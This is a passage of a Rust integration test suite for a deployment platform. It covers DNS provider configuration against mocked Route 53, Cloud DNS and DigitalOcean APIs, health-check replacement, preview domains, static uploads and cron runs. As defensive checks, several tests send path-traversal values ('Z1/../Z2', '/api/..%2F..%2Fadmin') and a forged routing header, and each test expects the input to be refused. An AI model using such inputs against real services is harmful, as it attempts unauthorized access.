                (_, r53) if r53.starts_with("/r53/2013-04-01/hostedzone/Z0123ABC/rrset") => {
                    // The session's signature, checked as AWS does: its key, the body's hash, and the
                    // session token among the signed headers.
                    let headers: Vec<(&str, &str)> = h.iter().map(|(k, v)| (k.as_str(), v.to_str().unwrap_or_default())).collect();
                    let req = s3_proto::sigv4::Request { method: method.as_str(), path: &path, query: &query, headers: &headers };
                    let signed = s3_proto::sigv4::authenticate_service(&req, code_sql::now_ms() / 1000, "route53", &hex::encode(Sha256::digest(&b)), |key| (key == "ASIAROLL").then(|| "aws-secret".to_string()));
                    if !matches!(signed, Ok(Some(_))) || header("x-amz-security-token") != "aws-session" || !header("authorization").contains("SignedHeaders=host;x-amz-date;x-amz-security-token") {
                        return (StatusCode::FORBIDDEN, "<ErrorResponse><Error><Code>SignatureDoesNotMatch</Code><Message>not this session's signature</Message></Error></ErrorResponse>".to_string());
                    }
                    if method == "GET" {
                        // A listing starts at the name and goes on to the zone's later names.
                        let name = query.strip_prefix("name=").and_then(|q| q.split_once(".&")).unwrap().0;
                        let own = match p.txt.lock().get(name) {
                            Some(v) => format!("<ResourceRecordSet><Name>{name}.</Name><Type>TXT</Type><TTL>300</TTL><ResourceRecords><ResourceRecord><Value>{v}</Value></ResourceRecord></ResourceRecords></ResourceRecordSet>"),
                            None if name == "www.aws.acme.dev" && old("r53") => "<ResourceRecordSet><Name>www.aws.acme.dev.</Name><Type>A</Type><TTL>60</TTL><ResourceRecords><ResourceRecord><Value>192.0.2.7</Value></ResourceRecord></ResourceRecords></ResourceRecordSet>".to_string(),
                            None => String::new(),
                        };
                        return (StatusCode::OK, format!("<ListResourceRecordSetsResponse><ResourceRecordSets>{own}<ResourceRecordSet><Name>www2.aws.acme.dev.</Name><Type>A</Type><TTL>60</TTL><ResourceRecords><ResourceRecord><Value>192.0.2.8</Value></ResourceRecord></ResourceRecords></ResourceRecordSet></ResourceRecordSets></ListResourceRecordSetsResponse>"));
                    }
                    let batch = s3_proto::xml::parse(&b).unwrap();
                    for change in batch.child("ChangeBatch").unwrap().child("Changes").unwrap().all("Change") {
                        let set = change.child("ResourceRecordSet").unwrap();
                        let (action, name, kind) = (change.text_of("Action").unwrap(), set.text_of("Name").unwrap().trim_end_matches('.'), set.text_of("Type").unwrap());
                        let values: Vec<&str> = set.child("ResourceRecords").unwrap().all("ResourceRecord").map(|r| r.text_of("Value").unwrap()).collect();
                        p.seen.lock().push(format!("r53 {action} {kind} {name} {}", values.join(",")));
                        match (action, kind) {
                            ("DELETE", "A") => drop(p.old.lock().insert("r53", false)),
                            ("UPSERT", "TXT") => {
                                p.txt.lock().insert(name.to_string(), values[0].to_string());
                                dns.add(name, "TXT", values[0].trim_matches('"'));
                            }
                            ("UPSERT", "CNAME") => dns.add(name, "CNAME", values[0]),
                            other => panic!("{other:?}"),
                        }
                    }
                    (StatusCode::OK, "<ChangeResourceRecordSetsResponse><ChangeInfo><Status>PENDING</Status></ChangeInfo></ChangeResourceRecordSetsResponse>".to_string())
                }
                ("POST", "/gsts/v1/token") => {
                    p.seen.lock().push(format!("gsts {} {}", json_body["audience"].as_str().unwrap(), json_body["subjectToken"].as_str().unwrap()));
                    answer(json!({"access_token": "federated", "token_type": "Bearer", "expires_in": 3600}))
                }
                ("POST", "/giam/v1/projects/-/serviceAccounts/dns@acme-prod.iam.gserviceaccount.com:generateAccessToken") if header("authorization") == "Bearer federated" => answer(json!({"accessToken": "sa-token"})),
                (_, gdns) if gdns.starts_with("/gdns/dns/v1/projects/acme-prod/managedZones/acme-dev/") && header("authorization") == "Bearer sa-token" => {
                    if method == "GET" {
                        // The challenge's name already says something else, and the name has a CNAME to its old host.
                        return answer(match query.as_str() {
                            "name=_roll-challenge.www.gcp.acme.dev.&maxResults=100" => json!({"rrsets": [{"name": "_roll-challenge.www.gcp.acme.dev.", "type": "TXT", "ttl": 60, "rrdatas": ["\"keep-me\""]}]}),
                            "name=www.gcp.acme.dev.&maxResults=100" => json!({"rrsets": [{"name": "www.gcp.acme.dev.", "type": "CNAME", "ttl": 60, "rrdatas": ["old.example."]}, {"name": "www2.gcp.acme.dev.", "type": "A", "ttl": 60, "rrdatas": ["192.0.2.8"]}]}),
                            other => panic!("{other}"),
                        });
                    }
                    p.seen.lock().push(format!("gdns {json_body}"));
                    for set in json_body["additions"].as_array().unwrap() {
                        let (name, txt) = (set["name"].as_str().unwrap().trim_end_matches('.'), set["type"] == "TXT");
                        for v in set["rrdatas"].as_array().unwrap() {
                            dns.add(name, if txt { "TXT" } else { "CNAME" }, v.as_str().unwrap().trim_matches('"').trim_end_matches('.'));
                        }
                    }
                    answer(json!({"status": "pending"}))
                }
                (_, digitalocean) if digitalocean.starts_with("/do/v2/domains/") && header("authorization") == "Bearer do-secret" => match (method.as_str(), &digitalocean["/do/v2/domains/".len()..]) {
                    ("GET", "acme.dev") => answer(json!({"domain": {"name": "acme.dev"}})),
                    ("GET", "acme.dev/records") => {
                        // The name's records, and (were its filter ever lost) another name's.
                        let name = query.strip_prefix("name=").and_then(|q| q.split_once(".acme.dev&")).unwrap().0;
                        let mut records = vec![json!({"id": 8, "type": "A", "name": "other", "data": "192.0.2.8"})];
                        if name == "www.do" && old("do") {
                            records.push(json!({"id": 7, "type": "A", "name": "www.do", "data": "192.0.2.7"}));
                        }
                        // A name that also takes mail, and one whose CNAME DigitalOcean refuses.
                        if name == "mail.do" {
                            records.extend([json!({"id": 5, "type": "A", "name": "mail.do", "data": "192.0.2.5"}), json!({"id": 4, "type": "MX", "name": "mail.do", "data": "mx.example.", "priority": 10})]);
                        }
                        if name == "gone.do" {
                            records.push(json!({"id": 6, "type": "A", "name": "gone.do", "data": "192.0.2.6"}));
                        }
                        records.extend(p.txt.lock().get(name).map(|v| json!({"id": 9, "type": "TXT", "name": name, "data": v})));
                        answer(json!({"domain_records": records}))
                    }
                    ("DELETE", "acme.dev/records/7") => {
                        p.old.lock().insert("do", false);
                        p.seen.lock().push("do DELETE 7".into());
                        (StatusCode::NO_CONTENT, String::new())
                    }
                    ("DELETE", "acme.dev/records/6") => {
                        p.seen.lock().push("do DELETE 6".into());
                        (StatusCode::NO_CONTENT, String::new())
                    }
                    ("POST", "acme.dev/records") if json_body["type"] == "CNAME" && json_body["name"] == "gone.do" => (StatusCode::UNPROCESSABLE_ENTITY, json!({"id": "unprocessable_entity", "message": "the zone is locked"}).to_string()),
                    ("POST", "acme.dev/records") => {
                        p.seen.lock().push(format!("do {json_body}"));
                        let (txt, name, data) = (json_body["type"] == "TXT", json_body["name"].as_str().unwrap(), json_body["data"].as_str().unwrap());
                        if txt {
                            p.txt.lock().insert(name.to_string(), data.to_string());
                        }
                        dns.add(&format!("{name}.acme.dev"), if txt { "TXT" } else { "CNAME" }, data.trim_end_matches('.'));
                        (StatusCode::CREATED, json!({"domain_record": {"id": 9}}).to_string())
                    }
                    _ => (StatusCode::NOT_FOUND, json!({"id": "not_found", "message": "The resource you were accessing could not be found."}).to_string()),
                },
                other => panic!("{other:?} {query}"),
            }
        }
    });
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    let w = world_full(
        |c| {
            // Every tenant's CNAME target is one name, so each domain's TXT challenge is written too.
            c.cname_target = Some("up.roll.test".into());
            let api = |p: &str| format!("http://{at}/{p}");
            c.dns_apis = apps_control::dns::DnsApis { aws_sts: api("sts"), route53: api("r53"), google_sts: api("gsts"), google_iam: api("giam"), cloud_dns: api("gdns"), digitalocean: api("do") };
        },
        false,
        |d| d.secrets = Arc::new(Keys),
    )
    .await;
    assert!(providers.dns.set(w.dns.clone()).is_ok());
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production/domains");
    let seen = |prefix: &str| providers.seen.lock().iter().filter(|s| s.starts_with(prefix)).cloned().collect::<Vec<_>>();
    let mut tokens = BTreeMap::new();
    for host in ["www.aws.acme.dev", "www.gcp.acme.dev", "www.do.acme.dev", "mail.do.acme.dev", "gone.do.acme.dev"] {
        let (st, d) = call(&w.api, "POST", &base, Some(json!({"hostname": host}))).await;
        assert_eq!((st, d["record"].as_str()), (StatusCode::CREATED, Some("both")), "{d}");
        tokens.insert(host, d["token"].as_str().unwrap().to_string());
    }

    // Route 53: the role and the zone, no key. The old host's address is named, not deleted.
    let configure = format!("{base}/www.aws.acme.dev/configure");
    let route53 = |replace: bool| json!({"provider": "route53", "role_arn": "arn:aws:iam::123456789012:role/roll-dns", "hosted_zone_id": "Z0123ABC", "replace": replace});
    assert_eq!(call(&w.api, "POST", &configure, Some(json!({"provider": "route53", "role_arn": "arn:aws:iam::123456789012:role/roll-dns", "hosted_zone_id": "Z1/../Z2"}))).await.0, StatusCode::BAD_REQUEST, "a zone id, nothing else in the path");
    assert!(providers.seen.lock().is_empty(), "nothing is asked of AWS for a body that's refused");
    let (st, v) = call(&w.api, "POST", &configure, Some(route53(false))).await;
    assert!(st == StatusCode::CONFLICT && v.to_string().contains("A 192.0.2.7") && !v.to_string().contains("192.0.2.8"), "{v}");
    let (st, v) = call(&w.api, "POST", &configure, Some(route53(true))).await;
    assert_eq!((st, v["status"].as_str()), (StatusCode::OK, Some("active")), "{v}");
    // roll's token for this environment and the audience no instance gets, swapped once a call.
    let sts = format!("sts AssumeRoleWithWebIdentity arn:aws:iam::123456789012:role/roll-dns jwt.roll-apps:{}:{id}:production.roll-apps-dns", w.project);
    assert_eq!(seen("sts"), [sts.clone(), sts]);
    // The challenge once (the second call found it there), then the address and the CNAME in one change.
    assert_eq!(seen("r53"), [format!("r53 UPSERT TXT _roll-challenge.www.aws.acme.dev \"{}\"", tokens["www.aws.acme.dev"]), "r53 DELETE A www.aws.acme.dev 192.0.2.7".to_string(), "r53 UPSERT CNAME www.aws.acme.dev up.roll.test".to_string()]);

    // Cloud DNS: the pool's provider, the project and the zone. The exchange names the provider;
    // the token's audience is roll's own there too, never the provider's name, which an
    // environment's writer could list for its instances.
    let cloud = json!({"provider": "clouddns", "workload_identity_provider": POOL, "project": "acme-prod", "managed_zone": "acme-dev", "service_account": "dns@acme-prod.iam.gserviceaccount.com"});
    let (st, v) = call(&w.api, "POST", &format!("{base}/www.gcp.acme.dev/configure"), Some(cloud)).await;
    assert_eq!((st, v["status"].as_str()), (StatusCode::OK, Some("active")), "{v}");
    assert_eq!(seen("gsts"), [format!("gsts //iam.googleapis.com/{POOL} jwt.roll-apps:{}:{id}:production.roll-apps-dns", w.project)]);
    let changes: Vec<Value> = seen("gdns").iter().map(|c| serde_json::from_str(&c[5..]).unwrap()).collect();
    // The value already at the challenge's name stays beside roll's; the old CNAME is deleted as it was listed.
    assert_eq!(changes[0], json!({"deletions": [{"name": "_roll-challenge.www.gcp.acme.dev.", "type": "TXT", "ttl": 60, "rrdatas": ["\"keep-me\""]}], "additions": [{"name": "_roll-challenge.www.gcp.acme.dev.", "type": "TXT", "ttl": 60, "rrdatas": ["\"keep-me\"", format!("\"{}\"", tokens["www.gcp.acme.dev"])]}]}));
    assert_eq!(changes[1], json!({"deletions": [{"name": "www.gcp.acme.dev.", "type": "CNAME", "ttl": 60, "rrdatas": ["old.example."]}], "additions": [{"name": "www.gcp.acme.dev.", "type": "CNAME", "ttl": 300, "rrdatas": ["up.roll.test."]}]}));

    // DigitalOcean: the customer's token, a reference the caller may reveal, never the token.
    let configure = format!("{base}/www.do.acme.dev/configure");
    assert_eq!(call(&w.api, "POST", &configure, Some(json!({"provider": "digitalocean", "digitalocean_token": "do-secret"}))).await.0, StatusCode::BAD_REQUEST, "a reference, never the token");
    assert_eq!(call(&w.api, "POST", &configure, Some(json!({"provider": "digitalocean", "digitalocean_token": "roll://production/OTHER"}))).await.0, StatusCode::FORBIDDEN);
    let ocean = |replace: bool| json!({"provider": "digitalocean", "digitalocean_token": "roll://production/DO_TOKEN", "replace": replace});
    let (st, v) = call(&w.api, "POST", &configure, Some(ocean(false))).await;
    assert!(st == StatusCode::CONFLICT && v.to_string().contains("A 192.0.2.7") && !v.to_string().contains("192.0.2.8"), "{v}");
    let (st, v) = call(&w.api, "POST", &configure, Some(ocean(true))).await;
    assert_eq!((st, v["status"].as_str()), (StatusCode::OK, Some("active")), "{v}");
    // Its records are named under the account's domain, and a CNAME's target ends in a dot there.
    assert_eq!(seen("do"), [format!("do {}", json!({"type": "TXT", "name": "_roll-challenge.www.do", "data": tokens["www.do.acme.dev"], "ttl": 300})), "do DELETE 7".to_string(), format!("do {}", json!({"type": "CNAME", "name": "www.do", "data": "up.roll.test.", "ttl": 300}))]);
    // A replace there is a delete, then a write, not one change. Where the name also takes mail,
    // a CNAME can't be written at all: refused before its address is deleted.
    let (st, mx) = call(&w.api, "POST", &format!("{base}/mail.do.acme.dev/configure"), Some(ocean(true))).await;
    assert!(st == StatusCode::BAD_REQUEST && mx.to_string().contains("MX mx.example.") && mx.to_string().contains("nothing was changed"), "{mx}");
    // And where DigitalOcean refuses the CNAME after the address went, the answer says what went.
    let (st, gone) = call(&w.api, "POST", &format!("{base}/gone.do.acme.dev/configure"), Some(ocean(true))).await;
    assert!(st == StatusCode::BAD_REQUEST && gone.to_string().contains("the zone is locked") && gone.to_string().contains("roll deleted gone.do.acme.dev's A 192.0.2.6"), "{gone}");
    assert_eq!(seen("do DELETE"), ["do DELETE 7", "do DELETE 6"], "the name with mail kept its address");
    // Every call that reached a provider is in the audit trail, newest first: where, as what,
    // and what came of it, the refused ones too (they may have written or deleted something).
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    let configured: Vec<&Value> = trail.as_array().unwrap().iter().filter(|e| e["kind"] == "audit.domain.configured").collect();
    let of = |e: &Value| (e["data"]["hostname"].as_str().unwrap().to_string(), e["data"]["provider"].as_str().unwrap().to_string(), e["data"]["replace"].as_bool().unwrap(), e["data"]["result"].as_str().unwrap().to_string());
    let row = |host: &str, provider: &str, replace: bool, result: &str| (host.to_string(), provider.to_string(), replace, result.to_string());
    assert_eq!(
        configured.iter().map(|e| of(e)).collect::<Vec<_>>(),
        [
            row("gone.do.acme.dev", "digitalocean", true, "failed"),
            row("mail.do.acme.dev", "digitalocean", true, "failed"),
            row("www.do.acme.dev", "digitalocean", true, "written"),
            row("www.do.acme.dev", "digitalocean", false, "blocked"),
            row("www.gcp.acme.dev", "clouddns", false, "written"),
            row("www.aws.acme.dev", "route53", true, "written"),
            row("www.aws.acme.dev", "route53", false, "blocked"),
        ],
        "{trail}"
    );
    assert_eq!(configured[5]["data"], json!({"actor": null, "provider": "route53", "role_arn": "arn:aws:iam::123456789012:role/roll-dns", "hosted_zone_id": "Z0123ABC", "hostname": "www.aws.acme.dev", "replace": true, "result": "written"}), "what roll acted as, and no key");
    assert_eq!(configured[4]["data"]["service_account"], "dns@acme-prod.iam.gserviceaccount.com");
    let (_, all) = call(&w.api, "GET", &base, None).await;
    assert!(["aws-secret", "aws-session", "do-secret", "federated", "sa-token", "jwt.", "DO_TOKEN"].iter().all(|s| !all.to_string().contains(s) && !v.to_string().contains(s) && !trail.to_string().contains(s) && !gone.to_string().contains(s)), "{all} {trail}");
}

/// A running instance whose health check keeps failing (its port still open) is replaced, and
/// the environment's log says why.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_running_instance_that_fails_its_health_check_is_replaced() {
    let w = world_with(|cfg| cfg.live.health_every = Duration::from_millis(10)).await;
    let (svc, d) = image_service(&w, "api", json!({"port": 80, "health_path": "/healthz", "min_instances": 1})).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    let running = |w: &World| w.fake.instances(&id).into_iter().filter(|(_, _, st)| *st == FakeState::Running).map(|(n, _, _)| n).collect::<Vec<_>>();
    let first = running(&w).pop().expect("min_instances 1 keeps one up");
    w.fake.sicken(&first);
    let mut replaced = false;
    for _ in 0..300 {
        let now = running(&w);
        if !now.contains(&first) && !now.is_empty() {
            replaced = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(replaced, "{:?}", w.fake.instances(&id));
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs"), None).await;
    assert!(log.to_string().contains("health check /healthz failed"), "{log}");
}

/// A project's own preview domain (Vercel's preview deployment suffix): a wildcard verified as a
/// custom domain is; a preview environment answers to its `preview_host` one label under it, and
/// any other label is none of roll apps'.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_preview_environment_answers_under_its_projects_preview_domain() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/projects/{}/preview-domain", w.project);
    assert_eq!(call(&w.api, "GET", &base, None).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"hostname": "preview.acme.dev"}))).await.0, StatusCode::BAD_REQUEST, "a wildcard");
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"hostname": "*.preview.acme.dev"}))).await;
    assert_eq!((st, d["status"].as_str()), (StatusCode::CREATED, Some("pending")), "{d}");
    // A preview environment and its label (roll previews sets it on the pv- environment it makes).
    let pv = format!("/v1/apps/services/{id}/environments/pv-1");
    assert_eq!(call(&w.api, "PUT", &pv, Some(json!({"ephemeral": true, "preview_host": "Web_PR1"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &pv, Some(json!({"ephemeral": true, "preview_host": "web-pr1-shop"}))).await;
    assert_eq!((st, e["preview_host"].as_str()), (StatusCode::OK, Some("web-pr1-shop")), "{e}");
    let (_, r) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
    settled(&w, &id, "pv-1", r["id"].as_str().unwrap()).await;
    let other = format!("/v1/apps/services/{id}/environments/pv-2");
    assert_eq!(call(&w.api, "PUT", &other, Some(json!({"ephemeral": true, "preview_host": "web-pr1-shop"}))).await.0, StatusCode::CONFLICT, "one label an environment");
    // Not verified yet: nothing answers under it.
    assert_eq!(visit(&w, "web-pr1-shop.preview.acme.dev", "/").await.0, StatusCode::NOT_FOUND);
    w.dns.add("_roll-challenge.preview.acme.dev", "TXT", d["token"].as_str().unwrap());
    let (_, v) = call(&w.api, "POST", &format!("{base}/verify"), None).await;
    assert_eq!(v["status"], "active", "{v}");
    let (st, body) = visit(&w, "web-pr1-shop.preview.acme.dev", "/").await;
    assert_eq!((st, body["deployment"].as_str()), (StatusCode::OK, r["id"].as_str()), "{body}");
    assert_eq!(visit(&w, "someone-else.preview.acme.dev", "/").await.0, StatusCode::NOT_FOUND, "another label is none of roll apps'");
    // With roll previews' router on the node, such a label is its (a preview on roll's own
    // runtime), the request as it came; one held by an environment stays roll apps'.
    struct Previews;
    #[async_trait::async_trait]
    impl apps_control::integrations::PreviewRouter for Previews {
        async fn serve(&self, req: axum::extract::Request) -> axum::response::Response {
            use axum::response::IntoResponse;
            format!("previews for {}", req.headers()["host"].to_str().unwrap()).into_response()
        }
    }
    w.apps.set_preview_router(Arc::new(Previews));
    let req = Request::builder().uri("/").header("host", "someone-else.preview.acme.dev").body(Body::empty()).unwrap();
    let resp = w.public.clone().oneshot(req).await.unwrap();
    let text = String::from_utf8(axum::body::to_bytes(resp.into_body(), 1 << 16).await.unwrap().to_vec()).unwrap();
    assert_eq!(text, "previews for someone-else.preview.acme.dev");
    assert_eq!(visit(&w, "web-pr1-shop.preview.acme.dev", "/").await.1["deployment"].as_str(), r["id"].as_str());
    assert_eq!(visit(&w, "nobody.elsewhere.dev", "/").await.0, StatusCode::NOT_FOUND, "only under an active preview domain");
    // Another project can't take it, nor a service's custom domain.
    let p2 = w.apps.deps.workspace.as_ref().unwrap().create("", "other", "", None).unwrap().id;
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/projects/{p2}/preview-domain"), Some(json!({"hostname": "*.preview.acme.dev"}))).await.0, StatusCode::CONFLICT);
    // Gone: its names answer nothing.
    assert_eq!(call(&w.api, "DELETE", &base, None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(visit(&w, "web-pr1-shop.preview.acme.dev", "/").await.0, StatusCode::NOT_FOUND);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn roll_up_deploys_an_uploaded_tree() {
    let w = world().await;
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "local", "source": {"kind": "upload"} }))).await;
    let id = svc["id"].as_str().unwrap().to_string();
    assert!(svc["environments"][0]["latest"].is_null(), "an upload service waits for `roll up`");
    let tree = tempfile::tempdir().unwrap();
    std::fs::write(tree.path().join("index.html"), "<h1>hi</h1>").unwrap();
    let mut bundle = Vec::new();
    roll_fetch::pack(&mut bundle, &Default::default(), Some(tree.path()), roll_fetch::Limits::default()).unwrap();
    let req = Request::post(format!("/v1/apps/services/{id}/environments/production/deploys")).header("content-type", "application/gzip").body(Body::from(bundle)).unwrap();
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);
    let d: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["trigger"].as_str(), d["plan"]["provider"].as_str()), (Some("active"), Some("upload"), Some("static")), "{d}");
    // The image is the deployment's now; the uploaded tree is kept only as its source (until the
    // deployment is pruned), never read by a build again.
    let uploads = w.apps.cfg.home.join("apps/uploads");
    assert_eq!(std::fs::read_dir(&uploads).map(|d| d.count()).unwrap_or(0), 1, "the upload kept as the deployment's source");
    // A variable changes: a redeploy runs the same image with it, no upload and no build.
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"GREETING": "hej", "FAKE_ECHO": "GREETING"}}))).await;
    assert_eq!(call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await.0, StatusCode::BAD_REQUEST, "nothing to deploy without an upload");
    let builds = Fake::count(&w.fake.counts.builds);
    let (st, r) = call(&w.api, "POST", &format!("{base}/redeploy"), None).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{r}");
    let r = settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    assert_eq!((r["status"].as_str(), r["trigger"].as_str()), (Some("active"), Some("settings")), "{r}");
    assert_eq!(r["image"], d["image"]);
    assert_eq!(Fake::count(&w.fake.counts.builds), builds, "no build");
    // A retry with its Idempotency-Key answers the same redeploy.
    let keyed = |w: &World| {
        let (api, base) = (w.api.clone(), base.clone());
        async move {
            let req = Request::post(format!("{base}/redeploy")).header("idempotency-key", "redeploy-1").body(Body::empty()).unwrap();
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap())
        }
    };
    let (st1, k1) = keyed(&w).await;
    let (st2, k2) = keyed(&w).await;
    assert_eq!((st1, st2, &k1["id"]), (StatusCode::ACCEPTED, StatusCode::ACCEPTED, &k2["id"]), "{k1} {k2}");
    settled(&w, &id, "production", k1["id"].as_str().unwrap()).await;
    let (_, env) = call(&w.api, "GET", &base, None).await;
    // A static upload: its files answer (no instance reads variables at run time), with its
    // own `_redirects` and `_headers`, which aren't served themselves.
    let h = host(&env["url"]);
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
    let site = |path: &str| {
        let req = Request::builder().uri(path).header("host", h.as_str()).body(Body::empty()).unwrap();
        w.public.clone().oneshot(req)
    };
    let r = site("/old?v=2").await.unwrap();
    assert_eq!((r.status(), r.headers()["location"].to_str().unwrap()), (StatusCode::PERMANENT_REDIRECT, "/assets/app.js?v=2"));
    let r = site("/assets/app.js").await.unwrap();
    assert_eq!(r.headers()["cache-control"], "public, max-age=31536000, immutable");
    assert_eq!(site("/app/settings").await.unwrap().status(), StatusCode::OK, "a rewrite to its index");
    assert_eq!(site("/_redirects").await.unwrap().status(), StatusCode::NOT_FOUND);
    // A page loaded before the next deploy still gets its old chunks (skew protection); the new
    // site has its own, and a fingerprinted name no deployment had is still missing.
    let chunk = |image: &Value| {
        let h = image.as_str().unwrap().bytes().fold(0xcbf2_9ce4_8422_2325u64, |h, c| (h ^ c as u64).wrapping_mul(0x0100_0000_01b3));
        format!("/assets/chunk-{:08x}z9.js", h as u32)
    };
    let mut bundle = Vec::new();
    roll_fetch::pack(&mut bundle, &Default::default(), Some(tree.path()), roll_fetch::Limits::default()).unwrap();
    let req = Request::post(format!("/v1/apps/services/{id}/environments/production/deploys")).header("content-type", "application/gzip").body(Body::from(bundle)).unwrap();
    let d2: Value = serde_json::from_slice(&w.api.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    assert_ne!(d2["image"], d["image"]);
    // Live in the store a moment before it serves: until then the old site answers, and the new
    // chunk isn't one of its.
    for _ in 0..250 {
        if site(&chunk(&d2["image"])).await.unwrap().status() == StatusCode::OK {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    for (path, want) in [(chunk(&d["image"]), StatusCode::OK), (chunk(&d2["image"]), StatusCode::OK), ("/assets/chunk-0123abcdz9.js".to_string(), StatusCode::NOT_FOUND)] {
        let r = site(&path).await.unwrap();
        assert_eq!(r.status(), want, "{path}");
    }
    // `/api/* service:api/v1/:splat 200`: the project's api service answers on the site's origin.
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let r = site("/api/users?page=2").await.unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    let body: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(body["path"], "/v1/users", "{body}");
    assert_eq!(site("/api/..%2F..%2Fadmin").await.unwrap().status(), StatusCode::BAD_REQUEST, "never above the rule's path");
    // A private api: the site lets its visitors through by the project's rule; a visitor who
    // says it's a rewrite, straight to the api, still needs the api's access.
    let api_env = format!("/v1/apps/services/{}/environments/production", api["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "PUT", &api_env, Some(json!({"access": {"token": "api-only-token-0123456789"}}))).await.0, StatusCode::OK);
    assert_eq!(site("/api/users").await.unwrap().status(), StatusCode::OK);
    let forged = Request::builder().uri("/").header("host", host(&api["environments"][0]["url"])).header("x-roll-via-site", "1").body(Body::empty()).unwrap();
    assert_ne!(w.public.clone().oneshot(forged).await.unwrap().status(), StatusCode::OK);

    // `roll up --no-traffic`: the upload is built and checked at its own URL, nothing switched.
    let live = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["active"]["id"].clone();
    let mut bundle = Vec::new();
    roll_fetch::pack(&mut bundle, &Default::default(), Some(tree.path()), roll_fetch::Limits::default()).unwrap();
    let req = Request::post(format!("/v1/apps/services/{id}/environments/production/deploys")).header("content-type", "application/gzip").header("x-roll-no-traffic", "1").body(Body::from(bundle)).unwrap();
    let d: Value = serde_json::from_slice(&w.api.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "ready", "{d}");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["active"]["id"], live);
    // A deployment's image on its owner's machine (`docker load`): the runtime's archive of it.
    let req = Request::get(format!("/v1/apps/services/{id}/environments/production/deploys/{}/image", d["id"].as_str().unwrap())).body(Body::empty()).unwrap();
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!((resp.status(), resp.headers()["content-type"].to_str().unwrap().to_string()), (StatusCode::OK, "application/x-tar".to_string()));
    let tar = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    assert!(tar.starts_with("fake image "), "{tar}");
    let _ = Ordering::SeqCst;
}

/// A cron service run on demand: to its exit, recorded, its output its own; a failed run is an
/// event with its exit code, and a hung one is canceled without holding the next back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cron_runs_on_demand_to_its_exit() {
    let w = world().await;
    let (_, cron) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "nightly", "source": {"kind": "image", "image": "busybox"}, "run": {"type": "cron", "schedule": "0 3 * * *"} }))).await;
    let cid = cron["id"].as_str().unwrap().to_string();
    let dep = cron["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &cid, "production", &dep).await["status"], "active");
    let base = format!("/v1/apps/services/{cid}/environments/production");
    // Its next run is the schedule's next 03:00 UTC.
    let next = call(&w.api, "GET", &base, None).await.1["next_run_at"].as_i64().unwrap();
    let at = chrono::DateTime::from_timestamp_millis(next).unwrap();
    assert_eq!((chrono::Timelike::hour(&at), chrono::Timelike::minute(&at)), (3, 0));
    assert!(next > chrono::Utc::now().timestamp_millis() && next <= chrono::Utc::now().timestamp_millis() + 86_400_000);
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_EXIT": "0"}}))).await;
    // The variable reaches runs of a new deployment.
    let (_, d) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d = settled(&w, &cid, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "active", "{d}");
    let (st, run) = call(&w.api, "POST", &format!("{base}/runs"), None).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{run}");
    let mut last = Value::Null;
    for _ in 0..500 {
        let (_, runs) = call(&w.api, "GET", &format!("{base}/runs"), None).await;
